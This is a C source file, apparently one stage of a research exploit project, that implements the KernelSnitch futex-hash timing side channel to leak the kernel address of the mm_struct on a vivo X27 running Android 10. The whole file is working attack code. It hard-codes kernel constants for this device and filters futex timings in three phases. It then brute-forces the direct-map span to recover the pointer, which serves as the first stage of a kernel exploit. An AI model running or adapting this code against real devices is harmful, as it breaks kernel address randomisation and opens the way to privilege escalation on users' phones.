/* x27_ks.c — vivo X27 (PD1838, SM6150, Linux 4.14.117-perf+, Android 10)
 * KernelSnitch (NDSS'25) stage 1: leak current->mm via the futex hash
 * side channel.  Read-only w.r.t. kernel memory; no walk / no write.
 *
 * All X27 constants below are statically derived from boot/vmlinux.elf
 * (see docs/reference/device-x27.md):
 *
 *   futex_hashsize = roundup_pow_of_two(256 * num_possible_cpus())
 *                  = 256 * 8 = 2048            (futex_init, possible=0-7)
 *   hash_futex(key):
 *      key.private = { uaddr & PAGE_MASK @+0x00, current->mm @+0x08,
 *                      uaddr & 0xfff      @+0x10 }      (get_futex_key)
 *      h = jhash2(&key, 4 words, key.offset) & 2047
 *        word0 = (uaddr_page      ) lo,  word1 = (uaddr_page) hi
 *        word2 = (mm              ) lo,  word3 = (mm        ) hi
 *      (NOTE: word order differs from HLK-AL00 4.14.116 which hashes
 *       mm first — verified instruction-by-instruction on this image.)
 *
 *   mm_cachep = kmem_cache_create("mm_struct", 0x370, 0,
 *                                 SLAB_HWCACHE_ALIGN|SLAB_PANIC|SLAB_ACCOUNT)
 *      flags 0x04042000 -> align 64 -> object stride 0x380
 *      SLUB order 3 (0x8000), 36 objects per slab (36*0x380 = 0x7E00)
 *
 *   direct map: VA_BITS 39, PAGE_OFFSET 0xffffffc000000000,
 *      span 0x4000000000 (256 GiB); memstart_offset_seed only shifts the
 *      base by 1 GiB units, so scanning the full span covers it.
 *
 * Usage:
 *   x27_ks [--threads N] [--scan N] [--repeats N] [--cpu N]
 *          [--brute-threads N] [--no-brute] [--smoke]
 */
#define _GNU_SOURCE
#include <errno.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>
#include <linux/futex.h>

#ifndef FUTEX_WAIT_PRIVATE
#define FUTEX_WAIT_PRIVATE (FUTEX_WAIT | 128)
#endif
#ifndef FUTEX_WAKE_PRIVATE
#define FUTEX_WAKE_PRIVATE (FUTEX_WAKE | 128)
#endif

/* ---- X27 parameters -------------------------------------------------- */
#define KS_PAGE        4096u
#define HASH_BITS      11
#define HASH_MASK      ((1u << HASH_BITS) - 1u)      /* 2047 */
#define SLAB_BYTES     0x8000ull                     /* order 3 */
#define MM_STRIDE      0x380ull                      /* 0x370 aligned to 64 */
#define MM_OBJS        (SLAB_BYTES / MM_STRIDE)      /* 36 */
#define PM_START       0xffffffc000000000ull         /* PAGE_OFFSET, VA_BITS 39 */
#define PM_SPAN        0x4000000000ull               /* 256 GiB */
#define PM_BLOCKS      (PM_SPAN / SLAB_BYTES)        /* 2,097,152 */
#define MAX_REPEATS    256
#define MAX_THREADS    4096

static int g_threads = 2048;
static int g_scan = 16384;
static int g_repeats = 32;
static int g_cpu = 2;
static int g_brute_threads = 6;
static int g_do_brute = 1;
static int g_smoke = 0;

static uint64_t now_ns(void) {
    struct timespec t;
    clock_gettime(CLOCK_MONOTONIC, &t);
    return (uint64_t)t.tv_sec * 1000000000ull + (uint64_t)t.tv_nsec;
}

static int futex_wake(uint32_t *p, int op, uint32_t val) {
    return (int)syscall(__NR_futex, p, op, val, 0, 0, 0);
}

static void pin_cpu(int cpu) {
    cpu_set_t s;
    CPU_ZERO(&s);
    CPU_SET(cpu, &s);
    if (sched_setaffinity(0, sizeof(s), &s) != 0)
        printf("[ks] warn: sched_setaffinity(%d) failed errno=%d\n", cpu, errno);
}

static int cmp64(const void *a, const void *b) {
    uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;
    return (x > y) - (x < y);
}

static uint64_t ks_measure(uint32_t *p) {
    uint64_t v[MAX_REPEATS];
    int n = g_repeats;
    if (n > MAX_REPEATS) n = MAX_REPEATS;
    for (int i = 0; i < n; i++) {
        uint64_t a = now_ns();
        futex_wake(p, FUTEX_WAKE_PRIVATE, 0);
        v[i] = now_ns() - a;
    }
    qsort(v, (size_t)n, sizeof(v[0]), cmp64);
    return (v[0] + v[1] + v[2] + v[3]) / 4;
}

/* ---- jhash2 (linux/jhash.h, 4 words, inlined) ------------------------- */
#define JHASH_INITVAL 0xdeadbeefu
static inline uint32_t rol32(uint32_t w, unsigned s) {
    return (w << (s & 31)) | (w >> ((-s) & 31));
}
#define __jhash_mix(a, b, c) \
    a -= c; a ^= rol32(c, 4);  c += b; \
    b -= a; b ^= rol32(a, 6);  a += c; \
    c -= b; c ^= rol32(b, 8);  b += a; \
    a -= c; a ^= rol32(c, 16); c += b; \
    b -= a; b ^= rol32(a, 19); a += c; \
    c -= b; c ^= rol32(b, 4);  b += a;
#define __jhash_final(a, b, c) \
    c ^= b; c -= rol32(b, 14); \
    a ^= c; a -= rol32(c, 11); \
    b ^= a; b -= rol32(a, 25); \
    c ^= b; c -= rol32(b, 16); \
    a ^= c; a -= rol32(c, 4); \
    b ^= a; b -= rol32(a, 14); \
    c ^= b; c -= rol32(b, 24);

static uint32_t jhash2_4(uint32_t w0, uint32_t w1, uint32_t w2, uint32_t w3,
                         uint32_t init) {
    uint32_t a, b, c;
    a = b = c = JHASH_INITVAL + (4u << 2) + init;
    a += w0; b += w1; c += w2;
    __jhash_mix(a, b, c);
    a += w3;
    __jhash_final(a, b, c);
    return c;
}

/* X27 hash_futex: key[0] = page-aligned uaddr, key[1] = mm, offset @+0x10 */
static inline uint32_t ks_hash(uint64_t mm, uint64_t addr) {
    uint64_t page = addr & ~(uint64_t)(KS_PAGE - 1);
    uint32_t init = (uint32_t)(addr & (KS_PAGE - 1));
    return jhash2_4((uint32_t)page, (uint32_t)(page >> 32),
                    (uint32_t)mm, (uint32_t)(mm >> 32), init) & HASH_MASK;
}

/* ---- pile ------------------------------------------------------------- */
static uint32_t *g_pile;
static uint8_t *g_arena;
static volatile int g_ready, g_quit;

static void *ks_waiter(void *arg) {
    (void)arg;
    __atomic_add_fetch(&g_ready, 1, __ATOMIC_RELEASE);
    while (!g_quit) futex_wake(g_pile, FUTEX_WAIT_PRIVATE, 0);
    return NULL;
}

/* ---- brute force ------------------------------------------------------ */
struct ks_hit { uintptr_t addr; uint64_t ns1, ns2, ns3; };
static int ks_hit_desc(const void *a, const void *b) {
    const struct ks_hit *x = a, *y = b;
    return (x->ns1 < y->ns1) - (x->ns1 > y->ns1);
}
struct ks_brute {
    int tid, nthreads;
    uint64_t pile;
    volatile int *best_cnt;
    volatile uint64_t *best_mm;
    const struct ks_hit *hits;
    int nhits;
    volatile int *stop;
};
static void *ks_brute_fn(void *arg) {
    struct ks_brute *b = arg;
    int best = __atomic_load_n(b->best_cnt, __ATOMIC_RELAXED);
    uint64_t bestmm = 0;
    int nh = b->nhits;
    for (uint64_t blk = (uint64_t)b->tid; blk < PM_BLOCKS; blk += (uint64_t)b->nthreads) {
        if (__atomic_load_n(b->stop, __ATOMIC_RELAXED)) break;
        uint64_t base = PM_START + blk * SLAB_BYTES;
        for (unsigned k = 0; k < MM_OBJS; k++) {
            uint64_t mm = base + (uint64_t)k * MM_STRIDE;
            uint32_t h = ks_hash(mm, b->pile);
            int cnt = 0;
            for (int i = 0; i < nh; i++) {
                if (ks_hash(mm, b->hits[i].addr) == h) cnt++;
                else if (cnt + (nh - i - 1) <= best) break;
            }
            if (cnt > best) {
                best = cnt;
                bestmm = mm;
                if (cnt >= nh) {
                    __atomic_store_n(b->best_cnt, cnt, __ATOMIC_RELAXED);
                    __atomic_store_n(b->best_mm, mm, __ATOMIC_RELAXED);
                    __atomic_store_n(b->stop, 1, __ATOMIC_RELAXED);
                    return NULL;
                }
            }
        }
    }
    int prev = __atomic_load_n(b->best_cnt, __ATOMIC_RELAXED);
    while (best > prev) {
        if (__atomic_compare_exchange_n(b->best_cnt, &prev, best, 0,
                                        __ATOMIC_RELAXED, __ATOMIC_RELAXED)) {
            __atomic_store_n(b->best_mm, bestmm, __ATOMIC_RELAXED);
            break;
        }
    }
    return NULL;
}

/* ---- leak worker (runs in a forked child; its mm is what we leak) ----- */
struct ks_out {
    volatile int done;
    volatile int stage;
    volatile uint64_t mm;
    volatile int ncons;
    volatile int model_ok;
    volatile uint64_t t_empty, t_pile, t_dead, t_on;
    volatile int made, made2;
};

static void ks_worker(struct ks_out *o) {
    pin_cpu(g_cpu);
    long ps = sysconf(_SC_PAGESIZE);
    g_pile = mmap(NULL, (size_t)ps, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    g_arena = mmap(NULL, (size_t)g_scan * (size_t)ps + (size_t)ps,
                   PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
    if (g_pile == MAP_FAILED || g_arena == MAP_FAILED) {
        printf("[ks] mmap failed errno=%d\n", errno);
        o->mm = 0; o->done = 1; _exit(0);
    }
    memset(g_arena, 0, (size_t)ps);

    pthread_attr_t attr;
    pthread_attr_init(&attr);
    pthread_attr_setstacksize(&attr, 32768);
    pthread_t *tids = calloc(MAX_THREADS, sizeof(*tids));
    if (!tids) { o->mm = 0; o->done = 1; _exit(0); }
    g_quit = 0; g_ready = 0;
    unsigned made = 0;
    int nthreads = g_threads > MAX_THREADS ? MAX_THREADS : g_threads;
    for (; made < (unsigned)nthreads; made++)
        if (pthread_create(&tids[made], &attr, ks_waiter, NULL)) break;
    pthread_attr_destroy(&attr);
    {
        uint64_t tw = now_ns();
        while (__atomic_load_n(&g_ready, __ATOMIC_ACQUIRE) != made &&
               now_ns() - tw < 5000000000ull)
            sched_yield();
    }
    usleep(300000);
    uint64_t pile_addr = (uint64_t)(uintptr_t)g_pile;
    uint64_t t_empty = ks_measure((uint32_t *)(g_arena + 4096 + 8));
    uint64_t t_pile = ks_measure(g_pile);
    printf("[ks] made=%u ready=%d t_empty=%llu t_pile=%llu\n", made,
           __atomic_load_n(&g_ready, __ATOMIC_ACQUIRE),
           (unsigned long long)t_empty, (unsigned long long)t_pile);
    fflush(stdout);
    o->made = (int)made; o->t_empty = t_empty; o->t_pile = t_pile;

    if (g_smoke) {
        g_quit = 1;
        for (unsigned i = 0; i < made; i++) futex_wake(g_pile, FUTEX_WAKE_PRIVATE, 1);
        for (unsigned i = 0; i < made; i++) pthread_join(tids[i], NULL);
        o->mm = 0; o->model_ok = -1; o->done = 1;
        _exit(0);
    }

    /* Slow/fast discriminator: X27 t_pile (~60us at 2048 threads) vs
       t_empty (~1.6us).  Use the midpoint instead of an absolute 50us gate
       so the verdict tracks the measured pile cost on this device. */
    uint64_t slow_thr = t_empty + (t_pile > t_empty ? (t_pile - t_empty) / 2 : 10000);
    printf("[ks] slow_thr=%llu ns\n", (unsigned long long)slow_thr);
    struct ks_hit top[32];
    int topn = 32;
    memset(top, 0, sizeof(top));
    int nslow = 0, nvery = 0;
    for (int i = 1; i <= g_scan; i++) {
        size_t off = (size_t)i * KS_PAGE + (((size_t)i * 8u) & (KS_PAGE - 1));
        uint32_t *p = (uint32_t *)(g_arena + off);
        uint64_t ns = ks_measure(p);
        if (ns > slow_thr) nslow++;
        if (ns > 2 * slow_thr) nvery++;
        if (ns > top[topn - 1].ns1) {
            top[topn - 1].addr = (uintptr_t)p;
            top[topn - 1].ns1 = ns;
            top[topn - 1].ns2 = 0;
            qsort(top, (size_t)topn, sizeof(top[0]), ks_hit_desc);
        }
    }
    printf("[ks] scan done: nslow(>50us)=%d nvery(>200us)=%d\n", nslow, nvery);
    fflush(stdout);

    /* 3-phase differential: pile on (ns1 slow) -> torn down (ns2 fast) ->
     * rebuilt (ns3 slow).  Shared system buckets do not oscillate with us. */
    g_quit = 1;
    for (unsigned i = 0; i < made; i++) futex_wake(g_pile, FUTEX_WAKE_PRIVATE, 1);
    for (unsigned i = 0; i < made; i++) pthread_join(tids[i], NULL);
    usleep(100000);
    uint64_t t_dead = ks_measure((uint32_t *)(g_arena + 4096 + 8));
    struct ks_hit cand[32];
    int ncand = 0;
    for (int i = 0; i < topn && ncand < 8; i++) {
        if (!top[i].addr) continue;
        top[i].ns2 = ks_measure((uint32_t *)top[i].addr);
        if (top[i].ns1 > slow_thr && top[i].ns2 < t_dead + 2000)
            cand[ncand++] = top[i];
    }
    /* rebuild pile */
    g_quit = 0;
    __atomic_store_n(&g_ready, 0, __ATOMIC_RELEASE);
    unsigned made2 = 0;
    for (; made2 < (unsigned)nthreads; made2++)
        if (pthread_create(&tids[made2], NULL, ks_waiter, NULL)) break;
    {
        uint64_t tw = now_ns();
        while (__atomic_load_n(&g_ready, __ATOMIC_ACQUIRE) != made2 &&
               now_ns() - tw < 5000000000ull)
            sched_yield();
    }
    usleep(300000);
    uint64_t t_on = ks_measure((uint32_t *)(g_arena + 4096 + 8));
    struct ks_hit cons[32];
    int ncons = 0;
    for (int i = 0; i < ncand && ncons < 8; i++) {
        uint64_t ns3 = ks_measure((uint32_t *)cand[i].addr);
        if (ns3 > slow_thr) {
            cand[i].ns3 = ns3;
            cons[ncons++] = cand[i];
        }
    }
    o->stage = 1;
    o->made2 = (int)made2; o->t_dead = t_dead; o->t_on = t_on;
    printf("[ks] made2=%u t_empty=%llu t_pile=%llu t_dead=%llu t_on=%llu cons=%d\n",
           made2, (unsigned long long)t_empty, (unsigned long long)t_pile,
           (unsigned long long)t_dead, (unsigned long long)t_on, ncons);
    for (int i = 0; i < ncons; i++)
        printf("[ks] cons#%d addr=%#llx ns1=%llu ns2=%llu ns3=%llu\n", i,
               (unsigned long long)cons[i].addr, (unsigned long long)cons[i].ns1,
               (unsigned long long)cons[i].ns2, (unsigned long long)cons[i].ns3);
    fflush(stdout);

    /* High load can quantize timing to 0 -> reject rather than leak garbage. */
    if (ncons < 5 || t_empty < 100 || t_on < 100 || t_pile < 4 * t_empty) {
        printf("[ks] REJECT low-timing ncons=%d t_empty=%llu t_pile=%llu t_on=%llu\n",
               ncons, (unsigned long long)t_empty, (unsigned long long)t_pile,
               (unsigned long long)t_on);
        o->mm = 0; o->ncons = ncons; o->model_ok = 0; o->done = 1;
        _exit(0);
    }

    uint64_t found = 0;
    int best_cnt = 0;
    if (g_do_brute) {
        int nb = g_brute_threads;
        if (nb < 1) nb = 1;
        if (nb > 16) nb = 16;
        struct ks_brute b[16];
        pthread_t bt[16];
        volatile int bestc = 0;
        volatile uint64_t bestmm = 0;
        volatile int stop = 0;
        uint64_t t0 = now_ns();
        for (int i = 0; i < nb; i++) {
            b[i].tid = i; b[i].nthreads = nb;
            b[i].pile = pile_addr;
            b[i].best_cnt = &bestc; b[i].best_mm = &bestmm;
            b[i].hits = cons; b[i].nhits = ncons; b[i].stop = &stop;
            pthread_create(&bt[i], NULL, ks_brute_fn, &b[i]);
        }
        for (int i = 0; i < nb; i++) pthread_join(bt[i], NULL);
        uint64_t t1 = now_ns();
        best_cnt = bestc;
        found = (best_cnt >= 4) ? bestmm : 0;
        printf("[ks] brute done in %llums best_cnt=%d/%d mm=%#llx\n",
               (unsigned long long)((t1 - t0) / 1000000ull), best_cnt, ncons,
               (unsigned long long)found);
        fflush(stdout);
        if (found) {
            uint32_t h = ks_hash(found, pile_addr);
            for (int i = 0; i < ncons; i++)
                printf("[ks] verify#%d %s\n", i,
                       ks_hash(found, cons[i].addr) == h ? "COLLIDE-ok" : "MISMATCH");
        }
    }
    o->stage = 3;
    int model_ok = -1;
    if (found) {
        /* prediction test: fresh addresses, 90% must agree */
        uint32_t h = ks_hash(found, pile_addr);
        uint32_t *predc[48], *predn[48];
        int nc = 0, nn = 0;
        for (int i = 1; i <= g_scan && (nc < 48 || nn < 48); i++) {
            size_t off = (size_t)i * KS_PAGE + (((size_t)i * 8u) & (KS_PAGE - 1));
            uint32_t *p = (uint32_t *)(g_arena + off);
            if (ks_hash(found, (uintptr_t)p) == h) { if (nc < 48) predc[nc++] = p; }
            else if (nn < 48) predn[nn++] = p;
        }
        int okc = 0, okn = 0;
        for (int i = 0; i < nc; i++)
            if (ks_measure(predc[i]) > slow_thr) okc++;
        for (int i = 0; i < nn; i++)
            if (ks_measure(predn[i]) <= slow_thr) okn++;
        model_ok = (nc && nn && okc * 100 >= nc * 90 && okn * 100 >= nn * 90) ? 1 : 0;
        printf("[ks] predict coll=%d/%d noncoll=%d/%d -> model_ok=%d\n",
               okc, nc, okn, nn, model_ok);
        g_quit = 1;
    }
    o->ncons = ncons;
    o->model_ok = model_ok;
    o->mm = (found && model_ok == 1) ? found : 0;
    o->done = 1;
    printf("[ks] RESULT mm=%#llx page_base=%#llx ncons=%d model_ok=%d\n",
           (unsigned long long)o->mm,
           (unsigned long long)(o->mm & ~(SLAB_BYTES - 1)),
           ncons, model_ok);
    fflush(stdout);
    _exit(0);
}

int main(int argc, char **argv) {
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--threads") && i + 1 < argc) g_threads = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--scan") && i + 1 < argc) g_scan = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--repeats") && i + 1 < argc) g_repeats = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--cpu") && i + 1 < argc) g_cpu = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--brute-threads") && i + 1 < argc) g_brute_threads = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--no-brute")) g_do_brute = 0;
        else if (!strcmp(argv[i], "--smoke")) g_smoke = 1;
        else {
            printf("usage: %s [--threads N] [--scan N] [--repeats N] [--cpu N]"
                   " [--brute-threads N] [--no-brute] [--smoke]\n", argv[0]);
            return 2;
        }
    }
    if (g_threads < 1 || g_threads > MAX_THREADS) g_threads = 2048;
    if (g_scan < 1) g_scan = 16384;
    if (g_repeats < 4) g_repeats = 4;
    printf("[ks] x27 KernelSnitch: threads=%d scan=%d repeats=%d cpu=%d brute=%d/%d\n",
           g_threads, g_scan, g_repeats, g_cpu, g_do_brute, g_brute_threads);
    printf("[ks] hash: jhash2(page_lo,page_hi,mm_lo,mm_hi,off)&2047  slab: order3 0x8000 stride 0x380 objs %d  span %#llx..+%#llx\n",
           MM_OBJS, (unsigned long long)PM_START, (unsigned long long)PM_SPAN);
    fflush(stdout);

    struct ks_out *o = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                            MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (o == MAP_FAILED) { printf("mmap out failed\n"); return 1; }
    memset(o, 0, 4096);
    pid_t p = fork();
    if (p == 0) {
        ks_worker(o);
        _exit(0);
    }
    int st = 0;
    waitpid(p, &st, 0);
    printf("[ks] child %d exited status=%#x done=%d stage=%d\n",
           (int)p, st, o->done, o->stage);
    printf("[ks] SUMMARY mm=%#llx page_base=%#llx ncons=%d model_ok=%d\n",
           (unsigned long long)o->mm,
           (unsigned long long)(o->mm & ~(SLAB_BYTES - 1)),
           o->ncons, o->model_ok);
    return (o->mm && o->model_ok == 1) ? 0 : 1;
}
